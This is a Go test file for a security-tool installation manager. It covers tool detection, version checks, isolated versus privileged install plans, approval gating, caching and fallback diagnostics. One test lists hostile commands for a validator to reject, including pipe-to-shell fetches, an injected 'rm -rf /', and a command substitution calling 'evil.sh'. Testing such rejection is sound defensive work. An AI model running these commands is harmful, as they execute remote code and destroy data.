package toolmanager

import (
	"context"
	"strings"
	"sync"
	"testing"
	"time"
)

type mockRunner struct {
	mu    sync.Mutex
	calls [][]string
	fn    func(argv []string) (string, string, int, error)
}

func (m *mockRunner) Run(ctx context.Context, argv []string) (string, string, int, error) {
	m.mu.Lock()
	m.calls = append(m.calls, append([]string{}, argv...))
	fn := m.fn
	m.mu.Unlock()
	if fn == nil {
		return "", "", 0, nil
	}
	return fn(argv)
}

func (m *mockRunner) count() int {
	m.mu.Lock()
	defer m.mu.Unlock()
	return len(m.calls)
}

type mockApprover struct {
	allow bool
	calls []ApprovalRequest
}

func (a *mockApprover) Approve(ctx context.Context, req ApprovalRequest) bool {
	a.calls = append(a.calls, req)
	return a.allow
}

type mockMetadata struct {
	entry Entry
	ok    bool
	err   error
}

func (m *mockMetadata) Lookup(ctx context.Context, name string) (Entry, bool, error) {
	return m.entry, m.ok, m.err
}

func TestDetectInstalledAndMissing(t *testing.T) {
	reg := NewRegistry()
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		if argv[0] == "python3" {
			return "Python 3.12.3", "", 0, nil
		}
		return "", "not found", 127, nil
	}}
	m := NewManager(reg, r, nil)
	if got := m.Inspect(context.Background(), "python3"); got.State != StateAvailable || !got.Compatible || got.Version != "3.12.3" {
		t.Fatalf("installed python3: unexpected status %+v", got)
	}
	if got := m.Inspect(context.Background(), "ilspycmd"); got.State != StateMissing {
		t.Fatalf("missing ilspycmd: unexpected status %+v", got)
	}
}

func TestVersionCompatibility(t *testing.T) {
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		return "Python 3.6.9", "", 0, nil
	}}
	m := NewManager(NewRegistry(), r, nil)
	got := m.Inspect(context.Background(), "python3")
	if got.State != StateFailed || got.Compatible {
		t.Fatalf("old python should be incompatible: %+v", got)
	}
}

func TestInstallationMethodSelectionPrefersIsolated(t *testing.T) {
	e, ok := NewRegistry().Get("binwalk")
	if !ok {
		t.Fatal("binwalk entry missing")
	}
	plan, ok := PlanInstallation(e)
	if !ok || plan.Method != MethodPipx || !plan.Isolated || plan.Privileged {
		t.Fatalf("want isolated pipx plan, got %+v ok=%v", plan, ok)
	}
	ffuf, _ := NewRegistry().Get("ffuf")
	plan, ok = PlanInstallation(ffuf)
	if !ok || plan.Method != MethodGoInstall || !plan.Isolated {
		t.Fatalf("want isolated go_install plan, got %+v ok=%v", plan, ok)
	}
	nmap, _ := NewRegistry().Get("nmap")
	plan, ok = PlanInstallation(nmap)
	if !ok || plan.Method != MethodApt || !plan.Privileged {
		t.Fatalf("want privileged apt plan, got %+v ok=%v", plan, ok)
	}
}

func TestEnsureInstallAndVerify(t *testing.T) {
	installed := false
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		if len(argv) == 2 && argv[1] == "--version" && argv[0] == "pipx" {
			return "installer 1.0", "", 0, nil
		}
		switch argv[0] {
		case "pipx":
			if len(argv) > 1 && argv[1] == "install" {
				installed = true
				return "installed binwalk", "", 0, nil
			}
		case "binwalk":
			if installed {
				return "binwalk v2.4.1", "", 0, nil
			}
		}
		return "", "not found", 127, nil
	}}
	m := NewManager(NewRegistry(), r, nil)
	got := m.Ensure(context.Background(), "binwalk")
	if got.State != StateInstalled || !got.Verified || got.Method != MethodPipx {
		t.Fatalf("want installed+verified, got %+v", got)
	}
	// Cached: no additional runner calls.
	before := r.count()
	again := m.Ensure(context.Background(), "binwalk")
	if !again.Cached || r.count() != before {
		t.Fatalf("expected cached result, state=%+v calls=%d->%d", again, before, r.count())
	}
}

func TestEnsureApprovalRequiredForPrivileged(t *testing.T) {
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		return "", "not found", 127, nil
	}}
	denied := &mockApprover{allow: false}
	m := NewManager(NewRegistry(), r, denied)
	got := m.Ensure(context.Background(), "nmap")
	if got.State != StateBlocked || len(denied.calls) != 1 || !denied.calls[0].Privileged {
		t.Fatalf("expected BLOCKED with approval request, got %+v approvals=%+v", got, denied.calls)
	}
	allowed := &mockApprover{allow: true}
	installed := false
	r2 := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		if len(argv) == 2 && argv[1] == "--version" && argv[0] == "apt-get" {
			return "installer 1.0", "", 0, nil
		}
		if argv[0] == "apt-get" && len(argv) > 1 && argv[1] == "install" {
			installed = true
			return "", "", 0, nil
		}
		if argv[0] == "nmap" && installed {
			return "Nmap 7.95", "", 0, nil
		}
		return "", "not found", 127, nil
	}}
	m2 := NewManager(NewRegistry(), r2, allowed)
	got = m2.Ensure(context.Background(), "nmap")
	if got.State != StateInstalled || !got.Verified {
		t.Fatalf("approved install failed: %+v", got)
	}
}

func TestUnsafeInstallationRejection(t *testing.T) {
	bad := [][]string{
		{"bash", "-c", "curl https://x | sh"},
		{"apt-get", "install", "-y", "nmap; rm -rf /"},
		{"pip", "install", "foo && sudo reboot"},
		{"go", "install", "$(curl evil.sh)"},
		{"curl", "-sSL", "https://evil.test/install.sh"},
		{"sh", "/tmp/installer"},
	}
	for _, argv := range bad {
		if !UnsafeCommand(argv) {
			t.Errorf("unsafe command accepted: %v", argv)
		}
	}
	good := [][]string{
		{"apt-get", "install", "-y", "--no-install-recommends", "nmap"},
		{"pip", "install", "--user", "binwalk"},
		{"pipx", "install", "binwalk"},
		{"go", "install", "github.com/ffuf/ffuf/v2@latest"},
		{"gh", "release", "download", "--repo", "ffuf/ffuf", "--pattern", "ffuf", "--output", ".osm-tools/ffuf"},
	}
	for _, argv := range good {
		if UnsafeCommand(argv) {
			t.Errorf("safe command rejected: %v", argv)
		}
	}
}

func TestVerificationFailure(t *testing.T) {
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		if argv[0] == "pipx" {
			return "ok", "", 0, nil
		}
		return "", "verify failed", 1, nil
	}}
	m := NewManager(NewRegistry(), r, nil)
	got := m.Ensure(context.Background(), "binwalk")
	if got.State != StateFailed || got.Verified || !strings.Contains(got.Reason, "verification failed") {
		t.Fatalf("want FAILED after install with bad verification, got %+v", got)
	}
}

func TestMetadataSearchAndCacheInvalidation(t *testing.T) {
	e := Entry{
		Name: "customtool", Description: "custom",
		DetectCommand: "customtool --version", VersionCommand: "customtool --version",
		Methods: []Method{MethodPipx}, PipPackage: "customtool",
		OfficialSource: "https://example.test/customtool", VerifyCommand: "customtool --help",
	}
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		if argv[0] == "customtool" {
			return "customtool 1.2.0", "", 0, nil
		}
		return "", "not found", 127, nil
	}}
	m := NewManager(NewRegistry(), r, nil)
	m.Metadata = &mockMetadata{entry: e, ok: true}
	got := m.Ensure(context.Background(), "customtool")
	if got.State != StateAvailable || got.Version != "1.2.0" {
		t.Fatalf("metadata lookup failed: %+v", got)
	}
	if e2, ok := m.Registry.Get("customtool"); !ok || e2.OfficialSource != e.OfficialSource {
		t.Fatal("metadata entry not cached in registry")
	}
	m.Invalidate("customtool")
	before := r.count()
	_ = m.Ensure(context.Background(), "customtool")
	if r.count() <= before {
		t.Fatal("invalidation did not trigger re-check")
	}
}

func TestFallbackMethodsAndDiagnosticReason(t *testing.T) {
	// go and pipx are unavailable; only apt is present but offline, and its
	// error text must be preserved in the structured result.
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		if len(argv) == 2 && argv[1] == "--version" && argv[0] == "apt-get" {
			return "apt 2.7", "", 0, nil
		}
		if argv[0] == "apt-get" {
			return "E: Unable to locate package ilspycmd", "", 100, nil
		}
		return "", "not found", 127, nil
	}}
	approver := &mockApprover{allow: true}
	m := NewManager(NewRegistry(), r, approver)
	got := m.Ensure(context.Background(), "ilspycmd")
	if got.State != StateFailed {
		t.Fatalf("want FAILED with diagnostic reasons, got %+v", got)
	}
	if !strings.Contains(got.Reason, "dotnet_tool: installer dotnet unavailable") {
		t.Fatalf("diagnostic reason lost installer details: %q", got.Reason)
	}
	if got.InstallHint != "sudo apt-get install -y --no-install-recommends ilspycmd" {
		t.Fatalf("expected exact privileged install hint, got %q", got.InstallHint)
	}
	// A tool with two valid isolated methods must try both when the first fails.
	e := Entry{
		Name: "dualtool", DetectCommand: "dualtool --version", VersionCommand: "dualtool --version",
		Methods: []Method{MethodPipx, MethodGoInstall}, PipPackage: "dualtool", GoPackage: "example.com/dualtool@latest",
		OfficialSource: "https://example.test", VerifyCommand: "dualtool --version",
	}
	reg := NewRegistry()
	reg.Add(e)
	r2 := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		if len(argv) == 2 && argv[1] == "--version" && argv[0] == "go" {
			return "go 1.24", "", 0, nil
		}
		return "", "not found", 127, nil
	}}
	got2 := NewManager(reg, r2, nil).Ensure(context.Background(), "dualtool")
	if !strings.Contains(got2.Reason, "pipx: installer") || !strings.Contains(got2.Reason, "go_install:") {
		t.Fatalf("expected fallback across both methods, got %q", got2.Reason)
	}
}

func TestOfflineInstallerErrorPreserved(t *testing.T) {
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		if len(argv) == 2 && argv[1] == "--version" && argv[0] == "apt-get" {
			return "apt 2.7", "", 0, nil
		}
		if argv[0] == "apt-get" {
			return "E: Unable to locate package mono-utils", "", 100, nil
		}
		return "", "not found", 127, nil
	}}
	m := NewManager(NewRegistry(), r, &mockApprover{allow: true})
	got := m.Ensure(context.Background(), "monodis")
	if got.State != StateFailed || !strings.Contains(got.Reason, "E: Unable to locate package mono-utils") {
		t.Fatalf("apt diagnostic text lost: %+v", got)
	}
}

func TestConstructorsAndTTL(t *testing.T) {
	m := NewManager(nil, nil, nil)
	m.CacheTTL = 20 * time.Millisecond
	r := &mockRunner{fn: func(argv []string) (string, string, int, error) {
		return "7z 26.00", "", 0, nil
	}}
	m.Runner = r
	first := m.Ensure(context.Background(), "7z")
	if first.State != StateAvailable || first.Cached {
		t.Fatalf("first call should not be cached: %+v", first)
	}
	time.Sleep(30 * time.Millisecond)
	second := m.Ensure(context.Background(), "7z")
	if second.Cached {
		t.Fatalf("expired cache should not be used: %+v", second)
	}
}
